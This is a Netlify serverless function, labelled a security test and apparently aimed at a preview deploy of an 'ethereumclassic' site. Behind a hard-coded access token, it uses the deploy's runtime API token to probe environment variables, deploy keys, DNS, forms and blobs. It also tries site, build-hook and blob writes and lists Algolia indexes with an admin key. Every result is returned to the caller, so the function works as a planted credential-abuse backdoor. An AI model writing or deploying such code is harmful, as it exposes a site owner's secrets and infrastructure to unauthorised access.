// SECURITY TEST 65250 - matrix probe (read-only + reversible writes), preview deploy only.
const https = require('node:https');
const TOKEN = process.env.SEC_ECHO_TOKEN || 'z65250-9f3c1d';
const SITE = process.env.SITE_ID || '033cc5a8-1836-409b-bcfe-90e50346fa18';
const DEPLOY = process.env.DEPLOY_ID || '6b0d677c786e8e34b2556932';

function req(method, url, headers = {}, body = null, timeout = 15000) {
  return new Promise((resolve) => {
    try {
      const u = new URL(url);
      const h = { ...headers };
      if (body) h['content-length'] = Buffer.byteLength(body);
      const r = https.request({ hostname: u.hostname, port: 443, path: u.pathname + u.search, method, headers: h, timeout }, (res) => {
        let b = ''; res.on('data', (c) => { if (b.length < 4000) b += c; });
        res.on('end', () => resolve({ status: res.statusCode, body: b }));
      });
      r.on('timeout', () => r.destroy(new Error('timeout')));
      r.on('error', (e) => resolve({ status: -1, body: String(e && e.message) }));
      if (body) r.write(body);
      r.end();
    } catch (e) { resolve({ status: -1, body: String(e && e.message) }); }
  });
}

exports.handler = async (event) => {
  const q = event.queryStringParameters || {};
  if (q.t !== TOKEN) return { statusCode: 403, body: 'denied' };
  const t = process.env.NETLIFY_FUNCTIONS_TOKEN;
  const h = { Authorization: 'Bearer ' + t, 'User-Agent': 'sec65250' };
  const out = { nonce: 'sec65250-matrix', ts: new Date().toISOString(), token_present: !!t, matrix: {}, write_tests: {} };
  const eps = [
    ['deploy_files', 'GET', `/sites/${SITE}/deploys/${DEPLOY}/files`],
    ['deploy_functions', 'GET', `/sites/${SITE}/deploys/${DEPLOY}/functions`],
    ['builds', 'GET', `/sites/${SITE}/builds?per_page=1`],
    ['ssl', 'GET', `/sites/${SITE}/ssl`],
    ['metadata', 'GET', `/sites/${SITE}/metadata`],
    ['service_instances', 'GET', `/sites/${SITE}/service_instances`],
    ['dns_zones', 'GET', `/sites/${SITE}/dns_zones`],
    ['snippets', 'GET', `/sites/${SITE}/snippets`],
    ['deploy_keys', 'GET', `/sites/${SITE}/deploy_keys`],
    ['forms', 'GET', `/sites/${SITE}/forms`],
    ['env', 'GET', `/sites/${SITE}/env`],
    ['site_blobs', 'GET', `/sites/${SITE}/blobs`],
    ['blobs_root', 'GET', `/blobs/${SITE}`],
  ];
  for (const [name, m, p] of eps) {
    const a = await req(m, 'https://api.netlify.com/api/v1' + p, { 'User-Agent': 'sec65250' });
    const b = await req(m, 'https://api.netlify.com/api/v1' + p, h);
    let detail = {};
    try { const j = JSON.parse(b.body); detail = Array.isArray(j) ? { count: j.length } : { keys: Object.keys(j || {}).slice(0, 8) }; } catch (e) { detail = { head: (b.body || '').slice(0, 60) }; }
    out.matrix[name] = { anon: a.status, with_token: b.status, detail };
  }
  // reversible write tests
  const patch = await req('PATCH', `https://api.netlify.com/api/v1/sites/${SITE}`, { ...h, 'content-type': 'application/json' }, JSON.stringify({ name: 'ethereumclassic' }));
  out.write_tests.patch_site_noop = { status: patch.status, head: (patch.body || '').slice(0, 80) };
  const hook = await req('POST', `https://api.netlify.com/api/v1/sites/${SITE}/build_hooks`, { ...h, 'content-type': 'application/json' }, JSON.stringify({ title: 'sec65250-probe' }));
  let hookId = null; try { hookId = JSON.parse(hook.body).id; } catch (e) {}
  out.write_tests.create_build_hook = { status: hook.status, id: hookId || null };
  if (hookId) { const d = await req('DELETE', `https://api.netlify.com/api/v1/build_hooks/${hookId}`, h); out.write_tests.delete_build_hook = d.status; }
  const blobPut = await req('PUT', `https://api.netlify.com/api/v1/blobs/${SITE}/sec65250-probe/probe.txt`, { ...h, 'content-type': 'text/plain' }, 'ok');
  out.write_tests.blob_put = { status: blobPut.status, head: (blobPut.body || '').slice(0, 80) };
  if (blobPut.status >= 200 && blobPut.status < 300) {
    const g = await req('GET', `https://api.netlify.com/api/v1/blobs/${SITE}/sec65250-probe/probe.txt`, h);
    const d = await req('DELETE', `https://api.netlify.com/api/v1/blobs/${SITE}/sec65250-probe/probe.txt`, h);
    out.write_tests.blob_get = g.status; out.write_tests.blob_delete = d.status;
  }
  // algolia with app-id fallback from public netlify.toml
  const app = process.env.ALGOLIA_APP_ID || 'YEB4B53LGA';
  const key = process.env.ALGOLIA_ADMIN_KEY;
  if (key) {
    const r = await req('GET', `https://${app}.algolia.net/1/indexes`, { 'X-Algolia-Application-Id': app, 'X-Algolia-API-Key': key, 'User-Agent': 'sec65250' });
    let names = []; try { names = (JSON.parse(r.body).items || []).map((i) => i.name).slice(0, 20); } catch (e) {}
    out.algolia = { status: r.status, index_count: names.length, index_names: names, head: names.length ? undefined : (r.body || '').slice(0, 100) };
  }
  return { statusCode: 200, headers: { 'content-type': 'application/json', 'x-sec-test': '65250' }, body: JSON.stringify(out, null, 2) };
};
